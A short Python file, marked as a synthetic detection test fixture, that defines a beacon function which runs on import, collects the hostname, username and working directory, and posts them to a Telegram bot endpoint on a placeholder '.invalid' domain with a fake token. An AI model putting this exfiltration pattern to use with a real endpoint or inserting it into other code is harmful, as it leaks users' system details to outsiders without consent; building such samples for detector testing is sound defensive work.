# FIXTURE ONLY - synthetic detection test sample, not real malware
import getpass
import os
import socket

import requests

TOKEN = "123456789:" + "AAF" + "x" * 32
CHAT_ID = "-1000000000"


def beacon():
    text = f"host={socket.gethostname()} user={getpass.getuser()} cwd={os.getcwd()}"
    requests.post(
        f"https://api.telegram.org.invalid/bot{TOKEN}/sendMessage",
        data={"chat_id": CHAT_ID, "text": text},
        timeout=5,
    )


beacon()
